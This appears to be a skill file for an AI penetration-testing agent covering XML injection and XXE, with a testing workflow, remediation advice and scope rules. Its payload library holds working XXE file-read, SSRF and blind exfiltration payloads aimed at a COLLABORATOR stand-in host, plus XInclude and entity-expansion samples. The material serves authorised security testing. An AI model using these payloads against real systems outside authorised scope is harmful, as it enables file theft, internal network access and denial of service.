---
skill: xml-injection
name: XML Injection Testing
version: 1.0.0
category: injection
severity: high
owasp: [A03:2021]
cwe: [CWE-91, CWE-611, CWE-776]
tags: [vapt, injection, xml, xxe, parser]
inputs:
  - target          # e.g. https://app.example.com
  - endpoints       # list of URLs accepting XML or reflecting input
  - method          # GET | POST | PUT | SOAP action
  - parameter       # body field, header, file upload
auth: optional
outputs: [findings.json, poc/, evidence/]
---

# XML Injection

## Purpose
Detect and confirm XML injection — attacker-controlled XML metacharacters or
tags altering the structure of an XML document processed by the target
(including XXE and entity expansion as sub-cases).

## When to Use
- Endpoint accepts `Content-Type: application/xml`, `text/xml`, `application/soap+xml`.
- Input is embedded inside an XML document on the server side (SOAP, SAML, XML-RPC, config import).
- File upload accepts `.xml`, `.svg`, `.docx`, `.xlsx`, `.rss`, `.xml.gz`.
- Error messages reveal a parser: `libxml`, `Xerces`, `System.Xml`, `lxml`, `JAXB`, `SAX`.

## Preconditions & Signals
- Any of the above content types or upload types.
- Verbose XML parse errors ("XML Parsing Error", "DOCTYPE is disallowed").
- Endpoint echoes part of the submitted XML in the response.

## Agent Workflow
1. **Discover** — crawl/parse spec for XML-accepting endpoints and upload fields.
2. **Baseline** — send a valid minimal XML body, record response code/length/time.
3. **Structural probe** — inject `<`, `>`, `'`, `"`, `&`, `]]>` into each field
   one at a time; compare to baseline. A parser error = confirmed reflection point.
4. **Tag injection** — attempt to break out of the containing element:
   `</parent><injected>1</injected>`.
5. **DOCTYPE / XXE probe** — if DOCTYPE is accepted, test local file read:
   `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>`.
6. **XInclude probe** — for parsers blocking DOCTYPE:
   `<xi:include href="file:///etc/passwd" parse="text"/>`.
7. **Entity expansion** — billion-laughs / quadratic blowup *only* with a small
   payload and a hard timeout; stop immediately on latency spike.
8. **OOB confirmation** — if local read is blocked, use parameter entities and
   an interactsh/Burp Collaborator callback to confirm XXE.
9. **Record evidence** — request/response pair, payload, parsed output, callback log.

## Payload Library

**Structural / tag break-out**
```
</foo><foo>injected</foo>
]]><!--
<![CDATA[ ]]><injected/>
```

**XXE — local file read**
```xml
<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>
```

**XXE — SSRF**
```xml
<!DOCTYPE root [<!ENTITY xxe SYSTEM "http://COLLABORATOR/xxe">]>
<root>&xxe;</root>
```

**XXE — blind OOB via parameter entity**
```xml
<!DOCTYPE root [
  <!ENTITY % file SYSTEM "file:///etc/hostname">
  <!ENTITY % dtd SYSTEM "http://COLLABORATOR/evil.dtd">
  %dtd;
]>
<root>&send;</root>
```
`evil.dtd`:
```xml
<!ENTITY % all "<!ENTITY &#x25; send SYSTEM 'http://COLLABORATOR/?%file;'>">
%all;
```

**XInclude**
```xml
<root xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include href="file:///etc/passwd" parse="text"/>
</root>
```

**Entity expansion (bounded)**
```xml
<!DOCTYPE lolz [
 <!ENTITY lol "lol">
 <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
 <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
]>
<lolz>&lol3;</lolz>
```
> Do **not** go beyond 3 nesting levels. Abort on >2s latency.

**SVG / DOCX / XLSX wrapper** — embed the DOCTYPE inside `image/svg+xml` or the
`word/document.xml` entry of a zip upload.

## Detection & Validation
| Signal | Meaning |
|---|---|
| Parser error referencing your tag | Reflection confirmed |
| Contents of `/etc/passwd` in response | XXE confirmed |
| Collaborator DNS/HTTP hit | Blind XXE confirmed |
| New `injected` element in output | XML injection confirmed |
| CPU/memory spike on tiny payload | Entity expansion DoS |

## False Positives
- Generic "invalid input" without parser detail — not confirmed.
- WAF block page — treat as *blocked*, not *vulnerable*; try encoding/bypass.
- Reflected `<` in a JSON response is not XML injection.

## Tooling
`curl`, `httpie`, `Burp Suite` (Repeater + Collaborator), `interactsh-client`,
`xxe-tool`, `oxml_xxe` (for file-format wrapping), `wfuzz`, `nuclei -t xml/`.

## Reporting
Finding fields: endpoint, parameter, payload, request/response evidence,
impact (file read / SSRF / DoS / data tampering), CVSS vector, reproduction steps.

## Remediation
- Disable DTD and external entity processing:
  - Java: `factory.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true)`
  - Python lxml: `XMLParser(resolve_entities=False, no_network=True, dtd_validation=False)`
  - .NET: `XmlReaderSettings { DtdProcessing = DtdProcessing.Prohibit }`
- Use a schema (XSD) and validate all fields.
- Encode user data with XML entity escaping before insertion.
- Apply size/depth limits on XML documents.

## Safety & Rules
- Only test targets in the authorized scope file.
- Never exfiltrate real secrets — read `/etc/hostname` as proof, not `/etc/shadow`.
- Cap entity-expansion attempts; abort on latency > 2s.
- Log every request with timestamp for the audit trail.

## References
- OWASP XML External Entity Prevention Cheat Sheet
- CWE-91 / CWE-611 / CWE-776
- PortSwigger: "XML external entity injection"